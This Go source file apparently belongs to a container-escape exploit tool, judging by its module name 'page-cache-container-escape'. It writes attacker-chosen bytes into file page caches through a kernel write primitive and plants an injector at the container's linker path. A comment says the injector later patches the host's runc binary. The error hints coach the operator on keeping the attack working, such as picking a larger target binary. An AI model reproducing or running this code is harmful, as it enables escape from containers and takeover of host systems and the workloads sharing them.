package engine

import (
	"context"
	"errors"
	"fmt"
	"io/fs"
	"os"
	"strings"

	"page-cache-container-escape/internal/core"
)

// WritePageCache writes data at offset in the page cache of path through the
// selected primitive.
func WritePageCache(ctx context.Context, p core.Primitive, path string, offset int64, data []byte) error {
	session, err := p.OpenWrite(ctx, core.WriteTarget{Path: path})
	if err != nil {
		return err
	}
	if err := session.WriteAt(ctx, offset, data); err != nil {
		_ = session.Close()
		return err
	}
	return session.Close()
}

// ClassifyWriteError converts an internal write error into concise, user-facing
// cause and hint text. The raw error should be kept in diagnostics.
func ClassifyWriteError(err error, targetDesc string) (cause, hint string) {
	if err == nil {
		return "", ""
	}
	msg := strings.ToLower(err.Error())
	switch {
	case errors.Is(err, fs.ErrNotExist):
		return fmt.Sprintf("%s does not exist", targetDesc), "verify the target path inside the container"
	case errors.Is(err, fs.ErrPermission):
		return fmt.Sprintf("%s is not readable by this user", targetDesc), "run as a user with read access to the target file"
	case errors.Is(err, context.DeadlineExceeded):
		return fmt.Sprintf("writing %s timed out", targetDesc), "increase --timeout or verify primitive probe status"
	case errors.Is(err, context.Canceled):
		return fmt.Sprintf("writing %s was canceled", targetDesc), "re-run the command without canceling it"
	case strings.Contains(msg, "did not land"):
		return "page-cache write did not land within timeout", "kernel may be patched or the primitive is unavailable now"
	case strings.Contains(msg, "too small") || strings.Contains(msg, "would enlarge") || strings.Contains(msg, "outside target file"):
		return fmt.Sprintf("%s cannot hold the requested page-cache patch", targetDesc), "choose a larger target binary or verify the target size"
	case strings.Contains(msg, "enlarge") || strings.Contains(msg, "offset"):
		return fmt.Sprintf("%s is too small for the patch", targetDesc), "choose a larger target binary"
	default:
		return fmt.Sprintf("failed to write %s page cache", targetDesc), "see diagnostics for the underlying error"
	}
}

// WriteInjectorFile writes injector bytes to the container linker path. When
// the path is a runtime-created/persistent placeholder writable by this
// process, a normal direct write is much faster than page-cache race writes
// and works without the vulnerability (the injector itself still uses the
// primitive later to patch host runc). Existing read-only image linkers fall
// back to the selected primitive so the write stays memory-only.
func WriteInjectorFile(ctx context.Context, p core.Primitive, path string, data []byte, preferDirect bool) (string, error) {
	if preferDirect {
		if err := writeFileDirect(path, data, 0755); err == nil {
			return "direct", nil
		}
	}
	if err := WritePageCache(ctx, p, path, 0, data); err != nil {
		return "", err
	}
	return "page-cache", nil
}

func writeFileDirect(path string, data []byte, perm os.FileMode) error {
	f, err := os.OpenFile(path, os.O_WRONLY|os.O_TRUNC|os.O_CREATE, perm)
	if err != nil {
		return err
	}
	if _, err := f.Write(data); err != nil {
		f.Close()
		return err
	}
	_ = f.Chmod(perm)
	_ = f.Sync()
	if err := f.Close(); err != nil {
		return err
	}
	return nil
}
